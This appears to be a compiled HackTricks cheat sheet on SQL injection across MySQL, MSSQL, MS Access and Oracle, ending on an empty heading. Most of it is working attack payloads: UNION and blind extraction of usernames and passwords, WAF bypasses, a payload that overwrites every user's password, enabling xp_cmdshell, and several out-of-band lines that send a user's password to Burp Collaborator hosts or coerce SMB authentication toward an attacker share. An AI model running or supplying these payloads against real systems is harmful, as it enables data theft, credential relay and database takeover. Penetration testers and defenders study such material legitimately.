You can use stacked queries to **execute multiple queries in succession**. Note that while the subsequent queries are executed, the **results** are **not returned to the application**. Hence this technique is primarily of use in relation to **blind vulnerabilities** where you can use a second query to trigger a DNS lookup, conditional error, or time delay. **Oracle** doesn't support **stacked queries.** **MySQL, Microsoft** and **PostgreSQL** support them: `QUERY-1-HERE; QUERY-2-HERE`

> Source: HackTricks

---

## Bypass Column Names Restriction

First of all, notice that if the **original query and the table where you want to extract the flag from have the same amount of columns** you might just do: `0 UNION SELECT * FROM flag` It’s possible to **access the third column of a table without using its name** using a query like the following: `SELECT F.3 FROM (SELECT 1, 2, 3 UNION SELECT * FROM demo)F;`, so in an sqlinjection this would looks like:

```bash
# This is an example with 3 columns that will extract the column number 3 -1 UNION SELECT 0, 0, 0, F.3 FROM (SELECT 1, 2, 3 UNION SELECT * FROM demo)F;
```

Or using a **comma bypass**:

```bash
# In this case, it's extracting the third value from a 4 values table and returning 3 values in the "union select" -1 union select * from (select 1)a join (select 2)b join (select F.3 from (select * from (select 1)q join (select 2)w join (select 3)e join (select 4)r union select * from flag limit 1 offset 5)F)c
```

This trick was taken from [https://secgroup.github.io/2017/01/03/33c3ctf-writeup-shia/](https://secgroup.github.io/2017/01/03/33c3ctf-writeup-shia/)

> Source: HackTricks

---

## Column/tablename injection in SELECT list via subqueries

If user input is concatenated into the SELECT list or table/column identifiers, prepared statements won’t help because bind parameters only protect values, not identifiers. A common vulnerable pattern is:

```php
// Pseudocode $fieldname = $_REQUEST['fieldname']; // attacker-controlled $tablename = $modInstance->table_name; // sometimes also attacker-influenced $q = "SELECT $fieldname FROM $tablename WHERE id=?"; // id is the only bound param $stmt = $db->pquery($q, [$rec_id]);
```

Exploitation idea: inject a subquery into the field position to exfiltrate arbitrary data:

```sql
-- Legit SELECT user_name FROM vte_users WHERE id=1; -- Injected subquery to extract a sensitive value (e.g., password reset token) SELECT (SELECT token FROM vte_userauthtoken WHERE userid=1) FROM vte_users WHERE id=1;
```

Notes: - This works even when the WHERE clause uses a bound parameter, because the identifier list is still string-concatenated. - Some stacks additionally let you control the table name (tablename injection), enabling cross-table reads. - Output sinks may reflect the selected value into HTML/JSON, allowing XSS or token exfiltration directly from the response. Mitigations: - Never …

> Source: HackTricks

---

## Generic Bypasses

Blacklist using keywords - bypass using uppercase/lowercase

```sql
?id=1 AND 1=1# ?id=1 AnD 1=1# ?id=1 aNd 1=1#
```

Blacklist using keywords case insensitive - bypass using an equivalent operator

```
AND -> && -> %26%26 OR -> || -> %7C%7C = -> LIKE,REGEXP,RLIKE, not < and not > > X -> not between 0 and X WHERE -> HAVING --> LIMIT X,1 -> group_concat(CASE(table_schema)When(database())Then(table_name)END) -> group_concat(if(table_schema=database(),table_name,null))
```

> Source: HackTricks

---

## No commas bypass

No Comma - bypass using OFFSET, FROM and JOIN

```
LIMIT 0,1 -> LIMIT 1 OFFSET 0 SUBSTR('SQL',1,1) -> SUBSTR('SQL' FROM 1 FOR 1). SELECT 1,2,3,4 -> UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c JOIN (SELECT 4)d
```

> Source: HackTricks

---

## No spaces bypass

No Space (%20) - bypass using whitespace alternatives

```sql
?id=1%09and%091=1%09-- ?id=1%0Dand%0D1=1%0D-- ?id=1%0Cand%0C1=1%0C-- ?id=1%0Band%0B1=1%0B-- ?id=1%0Aand%0A1=1%0A-- ?id=1%A0and%A01=1%A0--
```

No Whitespace - bypass using comments

```sql
?id=1/*comment*/and/**/1=1/**/--
```

No Whitespace - bypass using parenthesis

```sql
?id=(1)and(1)=(1)--
```

> Source: HackTricks

---

## ORDER BY / identifier-based SQLi (PDO limitation)

Prepared statements **cannot bind identifiers** (column or table names). A common unsafe pattern is to take a user-controlled `sort` parameter and build `ORDER BY` using string concatenation, sometimes wrapping the input in backticks to “sanitize” it. This still enables SQLi because the identifier context is attacker-controlled. Vulnerable pattern:

```php
$sort = $_POST['sort']; $q = "SELECT id,item_name FROM items WHERE user_id=? ORDER BY `$sort`"; $stmt = $pdo->prepare($q); $stmt->execute([$user_id]);
```

Signals in traffic: - Sort parameter in **POST** (often `sort=column`), not a fixed allow-list. - Changing `sort` breaks the query or alters output ordering.

> Source: HackTricks

---

## SQLi via AST/filter-to-SQL converters (JSON_VALUE predicates)

Some frameworks **convert structured filter ASTs into raw SQL boolean fragments** (e.g., metadata filters or JSON predicates) and then **string-concatenate** those fragments into larger queries. If the converter **wraps string values as `'%s'` without escaping**, a single quote in user input terminates the literal and the rest is parsed as SQL. Example pattern (conceptual):

```sql
JSON_VALUE(metadata, '$.department') = '<user_value>'
```

Payload (URL-encoded): `%27%20OR%20%271%27%3D%271` → decoded: `' OR '1'='1` → predicate becomes:

```sql
JSON_VALUE(metadata, '$.department') = '' OR '1'='1'
```

> Source: HackTricks

---

## Scientific Notation WAF bypass

You can find a more in-depth explanation of this trick in the [GoSecure blog](https://www.gosecure.net/blog/2021/10/19/a-scientific-notation-bug-in-mysql-left-aws-waf-clients-vulnerable-to-sql-injection/).\ Basically you can use the scientific notation in unexpected ways for the WAF to bypass it:

```
-1' or 1.e(1) or '1'='1 -1' or 1337.1337e1 or '1'='1 ' or 1.e('')=
```

> Source: HackTricks

---

## Structured query-builder / raw-expression injection

Parameterized values do not help when attacker input is interpreted as part of a **query-builder AST**. If an API field expected to be a scalar reaches the builder without strict type and shape validation, a JSON object or array can select a builder directive instead of becoming bound data. For example, HoneySQL's `:raw` expression renders its argument as literal SQL, while `:lift` is intended to keep a sequence or map as a parameter value. During testing, focus on the **data-to-query-syntax boundary**, not only quote characters. Replace scalar identifiers with objects/arrays, add undocumented keys, repeat the test across JSON and form encodings, and compare errors, timing, row counts, and generated-SQL traces. Classic string payloads may miss this class because the attacker injects a valid AST node rather than escaping from a quoted literal. CVE-2026-72898 is an example: affected Metabase password-reset handling accepted an unexpected structured `user-id` value that became a HoneySQL raw expression. The following is only the request shape—the exact SQL expression and generated query are adapter/version-specific: ```http POST /api/session/reset_password HTTP/1.1 Host: …
```

> Source: HackTricks

---

## What is SQL injection?

An **SQL injection** is a security flaw that allows attackers to **interfere with an application's database queries**. This vulnerability can enable attackers to **view**, **modify**, or **delete** data they should not access, including other users' information or any data available to the application. Such actions may permanently alter the application's functionality or content, compromise the server, or cause a denial of service.

> Source: HackTricks

---

## Cypher Injection (Neo4j)

Cypher injection occurs when an application constructs a Neo4j Cypher query by concatenating untrusted input. An attacker may alter the query structure to read or modify graph data and, depending on enabled procedures and cloud integrations, reach additional secrets or services. Use parameterized queries for values and allowlist any identifiers or query fragments that cannot be parameterized. The references below contain practical discovery and exploitation examples.

> Source: HackTricks

---

## Comments

There are no comments in MS access, but apparently it's possible to remove the last of a query with a NULL char:

```sql
1' union select 1,2 from table%00
```

If this is not working you could always fix the syntax of the query:

```sql
1' UNION SELECT 1,2 FROM table WHERE ''='
```

> Source: HackTricks

---

## LIMIT

The **`LIMIT`** operator **isn't implemented**. However, it's possible to limit SELECT query results to the **first N table rows using the `TOP` operator**. `TOP` accepts as argument an integer, representing the number of rows to be returned.

```sql
1' UNION SELECT TOP 3 attr FROM table%00
```

Just like TOP you can use **`LAST`** which will get the **rows from the end**.

> Source: HackTricks

---

## String Concatenation

String concatenation is possible with `& (%26)` and `+ (%2b)` characters.

```sql
1' UNION SELECT 'web' %2b 'app' FROM table%00 1' UNION SELECT 'web' %26 'app' FROM table%00
```

> Source: HackTricks

---

## Enumerating tables

From [**here**](https://dataedo.com/kb/query/access/list-of-tables-in-the-database) you can see a query to get tables names:

```sql
select MSysObjects.name from MSysObjects where MSysObjects.type In (1,4,6) and MSysObjects.name not like '~*' and MSysObjects.name not like 'MSys*' order by MSysObjects.name
```

However, note that is very typical to find SQL Injections where you **don't have access to read the table `MSysObjects`**.

> Source: HackTricks

---

## .mdb File Name Guessing

**Database file name (.mdb)** can be inferred with the following query: `http://localhost/script.asp?id=1'+UNION+SELECT+1+FROM+name[i].realTable%00` Where **name[i] is a .mdb filename** and **realTable is an existent table** within the database. Although MS Access will always trigger an error message, it is possible to distinguish between an invalid filename and a valid .mdb filename.

> Source: HackTricks

---

## .mdb Password Cracker

[**Access PassView**](https://www.nirsoft.net/utils/accesspv.html) is a free utility that can be used to recover the main database password of Microsoft Access 95/97/2000/XP or Jet Database Engine 3.0/4.0.

> Source: HackTricks

---

## File Enumeration

The following attack vector can be used to **infer the existence of a file on the remote filesystem**. If the specified file exists, MS Access triggers an error message indicating that the database format is invalid: `http://localhost/script.asp?id=1'+UNION+SELECT+name+FROM+msysobjects+IN+'\boot.ini'%00` Another way to enumerate files consists into **specifying a database.table item**. **If** the specified **file exists**, MS Access displays a **database format error message**. `http://localhost/script.asp?id=1'+UNION+SELECT+1+FROM+C:\boot.ini.TableName%00`

> Source: HackTricks

---

## Web Root Directory Full Path

The knowledge of the **web root absolute path may facilitate further attacks**. If application errors are not completely concealed, the directory path can be uncovered trying to select data from an inexistent database. `http://localhost/script.asp?id=1'+ '+UNION+SELECT+1+FROM+FakeDB.FakeTable%00` MS Access responds with an **error message containing the web directory full pathname**.

> Source: HackTricks

---

## UNION Queries/Sub queries

In a SQLi you usually will want to somehow execute a new query to extract information from other tables. MS Access always requires that in **subqueries or extra queries a `FROM` is indicated**.\ So, if you want to execute a `UNION SELECT` or `UNION ALL SELECT` or a `SELECT` between parenthesis in a condition, you always **need to indicate a `FROM` with a valid table name**.\ Therefore, you need to know a **valid table name**.

```sql
-1' UNION SELECT username,password from users%00
```

> Source: HackTricks

---

## Brute-Forcing Columns names

You can **brute-force current columns names** with the chaining equals trick with:

```sql
'=column_name='
```

Or with a **group by**:

```sql
-1' GROUP BY column_name%00
```

Or you can brute-force column names of a **different table** with:

```sql
'=(SELECT TOP 1 column_name FROM valid_table_name)=' -1' AND (SELECT TOP 1 column_name FROM valid_table_name)%00
```

> Source: HackTricks

---

## Brute-forcing Tables names

Using the chaining equals technique you can also **bruteforce table names** with something like:

```sql
'=(select+top+1+'lala'+from+<table_name>)='
```

You can also use a more traditional way:

```sql
-1' AND (SELECT TOP 1 <table_name>)%00
```

_Feel free to check this in the online playground._ - Sqlmap common table names: [https://github.com/sqlmapproject/sqlmap/blob/master/data/txt/common-tables.txt](https://github.com/sqlmapproject/sqlmap/blob/master/data/txt/common-tables.txt) - There is another list in [http://nibblesec.org/files/MSAccessSQLi/MSAccessSQLi.html](http://nibblesec.org/files/MSAccessSQLi/MSAccessSQLi.html)

> Source: HackTricks

---

## Chaining equals + Substring

> [!WARNING] > This will allow you to exfiltrate values of the current table without needing to know the name of the table. **MS Access** allows **weird syntax** such as **`'1'=2='3'='asd'=false`**. As usually the SQL injection will be inside a **`WHERE`** clause we can abuse that. Imagine that you have SQL injection in an MS Access database and know or have guessed a column named `username`. Compare the application's responses to chained equality expressions and use the **`Mid`** function to exfiltrate that field through a **boolean injection**.

```sql
'=(Mid(username,1,3)='adm')='
```

If you know the **name of the table** and **column** to dump you can use a combination between `Mid` , `LAST` and `TOP` to **leak all the info** via boolean SQLi:

```sql
'=(Mid((select last(useranme) from (select top 1 username from usernames)),1,3)='Alf')='
```

_Feel free to check this in the online playground._

> Source: HackTricks

---

## Dumping data

We have already discussed the [**chaining equals technique**](ms-access-sql-injection.md#chaining-equals-+-substring) **to dump data from the current and other tables**. But there are other ways:

```sql
IIF((select mid(last(username),1,1) from (select top 10 username from users))='a',0,'ko')
```

In a nutshell, the query uses an “if-then” statement in order to trigger a “200 OK” in case of success or a “500 Internal Error” otherwise. Taking advantage of the TOP 10 operator, it is possible to select the first ten results. The subsequent usage of LAST allows to consider the 10th tuple only. On such value, using the MID operator, it is possible to perform a simple character comparison. Properly changing the index of MID and TOP, we can dump the content of the “username” field for all rows.

> Source: HackTricks

---

## Other Interesting functions

- `Mid('admin',1,1)` get substring from position 1 length 1 (initial position is 1) - `LEN('1234')` get length of string - `ASC('A')` get ascii value of char - `CHR(65)` get string from ascii value - `IIF(1=1,'a','b')` if then - `COUNT(*)` Count number of items

> Source: HackTricks

---

## Time-Based (Blind) Tricks

Jet/ACE SQL itself does **not** expose a native `SLEEP()` or `WAITFOR` function, so traditional time-based blind injections are limited. However, you can still introduce a measurable delay by forcing the engine to access a **network resource that is slow or does not answer**. Because the engine will try to open the file before returning the result, the HTTP response time reflects the round-trip latency to the attacker-controlled host.

```sql
' UNION SELECT 1 FROM SomeTable IN '\\10.10.14.3\doesnotexist\dummy.mdb'--
```

Point the UNC path to: * a SMB share behind a high-latency link * a host that drops the TCP handshake after `SYN-ACK` * a firewall sinkhole The extra seconds introduced by the remote lookup can be used as an **out-of-band timing oracle** for boolean conditions (e.g. pick a slow path only when the injected predicate is true). Microsoft documents the remote database behaviour and the associated registry kill-switch in KB5002984.

> Source: HackTricks

---

## This will be:

SELECT id, username, password FROM users WHERE username = 'admina'union select 1,'admin','testtest123' exec('select 1')--'

> Source: HackTricks

---

## **Alternative Error-Based vectors**

Error-based SQL injections typically resemble constructions such as `+AND+1=@@version--` and variants based on the «OR» operator. Queries containing such expressions are usually blocked by WAFs. As a bypass, concatenate a string using the %2b character with the result of specific function calls that trigger a data type conversion error on sought-after data. Some examples of such functions: - `SUSER_NAME()` - `USER_NAME()` - `PERMISSIONS()` - `DB_NAME()` - `FILE_NAME()` - `TYPE_NAME()` - `COL_NAME()` Example use of function `USER_NAME()`:

```
https://vuln.app/getItem?id=1'%2buser_name(@@version)--
```

> Source: HackTricks

---

## Active Directory enumeration

It may be possible to **enumerate domain users via SQL injection inside a MSSQL** server using the following MSSQL functions: - **`SELECT DEFAULT_DOMAIN()`**: Get current domain name. - **`master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator'))`**: If you know the name of the domain (_DOMAIN_ in this example) this function will return the **SID of the user Administrator** in hex format. This will look like `0x01050000000[...]0000f401`, note how the **last 4 bytes** are the number **500** in **big endian** format, which is the **common ID of the user administrator**.\ This function will allow you to **know the ID of the domain** (all the bytes except of the last 4). - **`SUSER_SNAME(0x01050000000[...]0000e803)`** : This function will return the **username of the ID indicated** (if any), in this case **0000e803** in big endian == **1000** (usually this is the ID of the first regular user ID created). Then you can imagine that you can brute-force user IDs from 1000 to 2000 and probably get all the usernames of the users of the domain. For example using a function like the following one: ```python def get_sid(n): domain = '0x0105000000000005150000001c00d1bcd181f1492bdfc236' …
```

> Source: HackTricks

---

## **Quick Exploitation: Retrieving Entire Table Contents in a Single Query**

[Trick from here](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/). A concise method for extracting the full content of a table in a single query involves utilizing the `FOR JSON` clause. This approach is more succinct than using the `FOR XML` clause, which requires a specific mode like "raw". The `FOR JSON` clause is preferred for its brevity. Here's how to retrieve the schema, tables, and columns from the current database: ````sql https://vuln.app/getItem?id=-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto-- In situations where error-based vectors are used, it's crucial to provide an alias or a name. This is because the output of expressions, if not provided with either, cannot be formatted as JSON. Here's an example of how this is done: ```sql https://vuln.app/getItem?id=1'+and+1=(select+concat_ws(0x3a,table_schema,table_name,column_name)a+from+information_schema.columns+for+json+auto)-- ```` ### Retrieving the Current Query [Trick from here](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/). For users granted the `VIEW SERVER STATE` permission on the server, it's possible to …
```

> Source: HackTricks

---

## MSSQL User Defined Function - SQLHttp <a href="#mssql-user-defined-function-sqlhttp" id="mssql-user-defined-function-sqlhttp"></a>

Creating a CLR UDF (Common Language Runtime User Defined Function), which is code authored in any .NET language and compiled into a DLL, to be loaded within MSSQL for executing custom functions, is a process that requires `dbo` access. This means it is usually feasible only when the database connection is made as `sa` or with an Administrator role. A Visual Studio project and installation instructions are provided in [this Github repository](https://github.com/infiniteloopltd/SQLHttp) to facilitate the loading of the binary into MSSQL as a CLR assembly, thereby enabling the execution of HTTP GET requests from within MSSQL. The core of this functionality is encapsulated in the `http.cs` file, which employs the `WebClient` class to execute a GET request and retrieve content as illustrated below:

```csharp
using System.Data.SqlTypes; using System.Net; public partial class UserDefinedFunctions { [Microsoft.SqlServer.Server.SqlFunction] public static SqlString http(SqlString url) { var wc = new WebClient(); var html = wc.DownloadString(url.Value); return new SqlString(html); } }
```

Before executing the `CREATE ASSEMBLY` SQL command, it is advised to run the following SQL snippet to …

> Source: HackTricks

---

## `OPENROWSET(BULK...)` and `BULK INSERT`

If you have stacked queries and bulk permissions, `OPENROWSET(BULK...)` is very handy in SQLi because it can both **read local files** and **touch attacker-controlled UNC paths**. When the login uses SQL Server authentication, remote file access is performed with the **SQL Server service account** security context, so this can leak or relay the **NetNTLM** of the service account instead of only reading a file.

```sql
-- Read a local file SELECT * FROM OPENROWSET(BULK N'C:/Windows/win.ini', SINGLE_CLOB) AS x; -- Error-based variant https://vuln.app/getItem?id=1+and+1=(select+x+from+OpenRowset(BULK+'C:/Windows/win.ini',SINGLE_CLOB)+R(x))-- -- SMB/UNC coercion CREATE TABLE #TEXTFILE (column1 NVARCHAR(100)); BULK INSERT #TEXTFILE FROM '\\attacker\share\file'; DROP TABLE #TEXTFILE;
```

```sql
# Check if you have it SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='ADMINISTER BULK OPERATIONS'; SELECT * FROM fn_my_permissions(NULL, 'DATABASE') WHERE permission_name='ADMINISTER DATABASE BULK OPERATIONS'; SELECT IS_SRVROLEMEMBER('bulkadmin');
```

On Azure SQL Database / Managed Instance the bulk providers are usually backed by **blob/URI** sources instead of on-prem …

> Source: HackTricks

---

## `fn_get_audit_file`

It requires the **`CONTROL SERVER`** permission on SQL Server 2019 and earlier. On SQL Server 2022+ **`VIEW SERVER SECURITY AUDIT`** is enough to read audit files.

```
https://vuln.app/getItem?id= 1%2b(select+1+where+exists(select+*+from+fn_get_audit_file('\\'%2b(select+pass+from+users+where+id=1)%2b'.x53bct5ize022t26qfblcsxwtnzhn6.burpcollaborator.net\',default,default)))
```

```sql
# Check if you have it SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name IN ('CONTROL SERVER', 'VIEW SERVER SECURITY AUDIT'); # Or doing Use master; EXEC sp_helprotect 'fn_get_audit_file';
```

> Source: HackTricks

---

## `fn_trace_gettable`

It requires the **`CONTROL SERVER`** permission.

```
https://vuln.app/ getItem?id=1+and+exists(select+*+from+fn_trace_gettable('\\'%2b(select+pass+from+users+where+id=1)%2b'.ng71njg8a4bsdjdw15mbni8m4da6yv.burpcollaborator.net\1.trc',default))
```

```sql
# Check if you have it SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name='CONTROL SERVER'; # Or doing Use master; EXEC sp_helprotect 'fn_trace_gettable';
```

> Source: HackTricks

---

## `fn_xe_file_target_read_file`

It requires **`VIEW SERVER STATE`** on SQL Server 2019 and earlier. On SQL Server 2022+ the relevant permission is **`VIEW SERVER PERFORMANCE STATE`** (or **`VIEW DATABASE PERFORMANCE STATE`** in database-scoped scenarios). In Azure SQL Database / Managed Instance the function reads `https://` blob URLs rather than local/UNC paths, so the classic `\\attacker\...` OOB trick is mainly useful against on-prem SQL Server.

```
https://vuln.app/getItem?id= 1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.064edw6l0h153w39ricodvyzuq0ood.burpcollaborator.net\1.xem',null,null))
```

```sql
# Check if you have it SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name IN ('VIEW SERVER STATE', 'VIEW SERVER PERFORMANCE STATE'); SELECT * FROM fn_my_permissions(NULL, 'DATABASE') WHERE permission_name='VIEW DATABASE PERFORMANCE STATE'; # Or doing Use master; EXEC sp_helprotect 'fn_xe_file_target_read_file';
```

> Source: HackTricks

---

## `sys.dm_os_enumerate_filesystem`, `sys.dm_os_file_exists`

If `xp_dirtree` / `xp_fileexist` have been revoked, recent research showed that DMFs such as `sys.dm_os_enumerate_filesystem` and `sys.dm_os_file_exists` can still **coerce SMB authentication** from the SQL Server service account and may even return filesystem metadata:

```sql
SELECT * FROM sys.dm_os_enumerate_filesystem('\\attacker\share', '*'); SELECT * FROM sys.dm_os_file_exists('\\attacker\share\file');
```

If you get permission errors, test from the current context and enumerate state-style permissions first:

```sql
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name IN ('VIEW SERVER STATE', 'VIEW SERVER PERFORMANCE STATE'); SELECT * FROM fn_my_permissions(NULL, 'DATABASE') WHERE permission_name IN ('VIEW DATABASE STATE', 'VIEW DATABASE PERFORMANCE STATE');
```

> Source: HackTricks

---

## `xp_cmdshell` <a href="#master-xp-cmdshell" id="master-xp-cmdshell"></a>

Obviously you could also use **`xp_cmdshell`** to **execute** something that triggers a **SSRF**. For more info **read the relevant section** in the page:

> Source: HackTricks

---

## `xp_dirtree`, `xp_fileexist`, `xp_subdirs` <a href="#limited-ssrf-using-master-xp-dirtree-and-other-file-stored-procedures" id="limited-ssrf-using-master-xp-dirtree-and-other-file-stored-procedures"></a>

Stored procedures like `xp_dirtree`, though not officially documented by Microsoft, have been described by others online due to their utility in network operations within MSSQL. These procedures are often used in Out of Band Data exfiltration, as showcased in various [examples](https://www.notsosecure.com/oob-exploitation-cheatsheet/) and [posts](https://gracefulsecurity.com/sql-injection-out-of-band-exploitation/). The `xp_dirtree` stored procedure, for instance, is used to make network requests, but it's limited to only TCP port 445. The port number isn't modifiable, but it allows reading from network shares. The usage is demonstrated in the SQL script below:

```sql
DECLARE @user varchar(100); SELECT @user = (SELECT user); EXEC ('master..xp_dirtree "\\' + @user + '.attacker-server\\aa"');
```

It's noteworthy that this method might not work on all system configurations, such as on `Microsoft SQL Server 2019 (RTM) - 15.0.2000.5 (X64)` running on a `Windows Server 2016 Datacenter` with default settings. Additionally, there are alternative stored procedures like `master..xp_fileexist` and `xp_subdirs` that can achieve similar outcomes. Further details on `xp_fileexist` can be found …

> Source: HackTricks

---

## This will be

… select * from users where username = ' admin' exec('sp_configure''show advanced options'',''1''reconfigure') exec('sp_configure''xp_cmdshell'',''1''reconfigure')-- ``` ## References - [1] [Advanced MSSQL Injection Tricks](https://swarm.ptsecurity.com/advanced-mssql-injection-tricks/) - [2] [AWS WAF Clients Left Vulnerable to SQL Injection Due to Unorthodox MSSQL Design Choice](https://gosecure.ai/blog/2023/06/21/aws-waf-clients-left-vulnerable-to-sql-injection-due-to-unorthodox-mssql-design-choice/) - [3] [SQL Server - UNC Path Injection Cheat Sheet](https://github.com/NetSPI/PowerUpSQL/wiki/SQL-Server---UNC-Path-Injection-Cheat-Sheet) - [4] [Where There Is MSSQL, There Is A Way](https://labs.reversec.com/posts/2026/05/where-there-is-mssql-there-is-a-way)
```

> Source: HackTricks

---

## This will be:

SELECT id, username, password FROM users WHERE username = 'admin' exec('update[users]set[password]=''a''')--'

> Source: HackTricks

---

## All injection

```sql
SELECT * FROM some_table WHERE double_quotes = "IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR'|"XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR"*/"
```

from [https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/](https://labs.detectify.com/2013/05/29/the-ultimate-sql-injection-payload/)

> Source: HackTricks

---

## Comments

```sql
-- MYSQL Comment # MYSQL Comment /* MYSQL Comment */ /*! MYSQL Special SQL */ /*!32302 10*/ Comment for MySQL version 3.23.02
```

> Source: HackTricks

---

## Detect number of columns

Using a simple ORDER

```
order by 1 order by 2 order by 3 ... order by XXX UniOn SeLect 1 UniOn SeLect 1,2 UniOn SeLect 1,2,3 ...
```

> Source: HackTricks

---

## Error-based exfiltration via `updatexml()`

When the application only returns SQL errors (not raw result sets), you can leak data through MySQL error strings:

```sql
dimension: id { type: number sql: updatexml(null, concat(0x7e, IFNULL((SELECT name FROM project_state LIMIT 1 OFFSET 0), 'NULL'), 0x7e, '///'), null) ;; }
```

`updatexml()` raises an XPATH error that embeds the concatenated string, so the value from the inner `SELECT` appears in the error response between delimiters (`0x7e` = `~`). Iterate `LIMIT 1 OFFSET N` to enumerate rows. This works even when the UI forces “boolean” tests because the error message is still surfaced.

> Source: HackTricks

---

## Flow

Remember that in "modern" versions of **MySQL** you can substitute "_**information_schema.tables**_" for "_**mysql.innodb_table_stats**_**"** (This could be useful to bypass WAFs).

```sql
SELECT table_name FROM information_schema.tables WHERE table_schema=database();#Get name of the tables SELECT column_name FROM information_schema.columns WHERE table_name="<TABLE_NAME>"; #Get name of the columns of the table SELECT <COLUMN1>,<COLUMN2> FROM <TABLE_NAME>; #Get values SELECT user FROM mysql.user WHERE file_priv='Y'; #Users with file privileges
```

> Source: HackTricks

---

## **Blind adding**

- `LPAD(version(),1...length(version()),'1')='asd'...` - `RPAD(version(),1...length(version()),'1')='asd'...` - `SELECT RIGHT(version(),1...length(version()))='asd'...` - `SELECT LEFT(version(),1...length(version()))='asd'...` - `SELECT INSTR('foobarbar', 'fo...')=1`

> Source: HackTricks

---

## **Blind one by one**

- `substr(version(),X,1)='r'` or `substring(version(),X,1)=0x70` or `ascii(substr(version(),X,1))=112` - `mid(version(),X,1)='5'`

> Source: HackTricks

---

## Useful functions

```sql
SELECT hex(database()) SELECT conv(hex(database()),16,10) # Hexadecimal -> Decimal SELECT DECODE(ENCODE('cleartext', 'PWD'), 'PWD')# Encode() & decpde() returns only numbers SELECT uncompress(compress(database())) #Compress & uncompress() returns only numbers SELECT replace(database(),"r","R") SELECT substr(database(),1,1)='r' SELECT substring(database(),1,1)=0x72 SELECT ascii(substring(database(),1,1))=114 SELECT database()=char(114,101,120,116,101,115,116,101,114) SELECT group_concat(<COLUMN>) FROM <TABLE> SELECT group_concat(if(strcmp(table_schema,database()),table_name,null)) SELECT group_concat(CASE(table_schema)When(database())Then(table_name)END) strcmp(),mid(),lpad(),rpad(),left(),right(),instr(),sleep()
```

> Source: HackTricks

---

## MySQL Union Based

```sql
UniOn Select 1,2,3,4,...,gRoUp_cOncaT(0x7c,schema_name,0x7c)+fRoM+information_schema.schemata UniOn Select 1,2,3,4,...,gRoUp_cOncaT(0x7c,table_name,0x7C)+fRoM+information_schema.tables+wHeRe+table_schema=... UniOn Select 1,2,3,4,...,gRoUp_cOncaT(0x7c,column_name,0x7C)+fRoM+information_schema.columns+wHeRe+table_name=... UniOn Select 1,2,3,4,...,gRoUp_cOncaT(0x7c,data,0x7C)+fRoM+...
```

> Source: HackTricks

---

## Executing queries through Prepared Statements

When stacked queries are allowed, it might be possible to bypass WAFs by assigning to a variable the hex representation of the query you want to execute (by using SET), and then use the PREPARE and EXECUTE MySQL statements to ultimately execute the query. Something like this:

```
0); SET @query = 0x53454c45435420534c454550283129; PREPARE stmt FROM @query; EXECUTE stmt; #
```

For more information please refer to [this blog post](https://karmainsecurity.com/impresscms-from-unauthenticated-sqli-to-rce).

> Source: HackTricks

---

## Information_schema alternatives

Remember that in "modern" versions of **MySQL** you can substitute _**information_schema.tables**_ for _**mysql.innodb_table_stats**_ or for _**sys.x$schema_flattened_keys**_ or for **sys.schema_table_statistics**

> Source: HackTricks

---

## Injection without SPACES (`/**/` comment trick)

Some applications sanitise or parse user input with functions such as `sscanf("%128s", buf)` which **stop at the first space character**. Because MySQL treats the sequence `/**/` as a comment *and* as whitespace, it can be used to completely remove normal spaces from the payload while keeping the query syntactically valid. Example time-based blind injection bypassing the space filter:

```http
GET /api/fabric/device/status HTTP/1.1 Authorization: Bearer AAAAAA'/**/OR/**/SLEEP(5)--/**/-'
```

Which the database receives as:

```sql
' OR SLEEP(5)-- -'
```

This is especially handy when: * The controllable buffer is restricted in size (e.g. `%128s`) and spaces would prematurely terminate the input. * Injecting through HTTP headers or other fields where normal spaces are stripped or used as separators. * Combined with `INTO OUTFILE` primitives to achieve full pre-auth RCE (see the MySQL File RCE section).

> Source: HackTricks

---

## MySQL history

You ca see other executions inside the MySQL reading the table: **sys.x$statement_analysis**

> Source: HackTricks

---

## Retrieving values without the column name

If at some point you know the name of the table but you don't know the name of the columns inside the table, you can try to find how may columns are there executing something like:

```bash
# When a True is returned, you have found the number of columns select (select "", "") = (SELECT * from demo limit 1); # 2columns select (select "", "", "") < (SELECT * from demo limit 1); # 3columns
```

Supposing there is 2 columns (being the first one the ID) and the other one the flag, you can try to bruteforce the content of the flag trying character by character:

```bash
# When True, you found the correct char and can start ruteforcing the next position select (select 1, 'flaf') = (SELECT * from demo limit 1);
```

More info in [https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952](https://medium.com/@terjanq/blind-sql-injection-without-an-in-1e14ba1d4952)

> Source: HackTricks

---

## Automating network primitives with ODAT

[ODAT](https://github.com/quentinhardy/odat) has distinct `utlhttp`, `httpuritype`, and `utltcp` modules. They test package usability, send requests, or scan ports **after obtaining Oracle credentials**; they do not automatically convert a web SQL-injection point into an OOB payload and there is no `dbms_cloud` module in the current release.

```bash
# Test each primitive with authenticated database access ./odat.py utlhttp -s 10.10.10.5 -d XE -U SCOTT -P tiger --test-module ./odat.py httpuritype -s 10.10.10.5 -d XE -U SCOTT -P tiger --test-module ./odat.py utltcp -s 10.10.10.5 -d XE -U SCOTT -P tiger --test-module # Scan an internal range from the database server ./odat.py utlhttp -s 10.10.10.5 -d XE -U SCOTT -P tiger \ --scan-ports 10.0.0.5 20-100
```

> Source: HackTricks

---

## Enumerating the effective network ACL surface

